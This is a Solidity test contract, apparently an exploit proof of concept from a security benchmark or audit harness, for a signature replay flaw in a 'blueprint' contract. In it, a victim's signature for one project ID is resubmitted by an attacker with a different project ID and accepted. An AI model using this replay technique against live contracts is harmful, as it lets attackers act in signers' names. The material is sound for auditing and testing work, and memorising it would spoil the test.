// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        string memory recParam = "recParam";
        string memory serverURL = "https://example.com";

        // Victim signs a proposal request for projectA
        bytes32 digest = blueprint.getRequestProposalDigest(projectA, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker replays the signature with projectB's projectId
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(projectB, recParam, serverURL, sig);

        // Harmful outcome: victim's signature was accepted for an unrelated project
        assertEq(blueprint.getLatestUserProjectID(victim), projectB, "projectId substitution replay failed");
    }
}
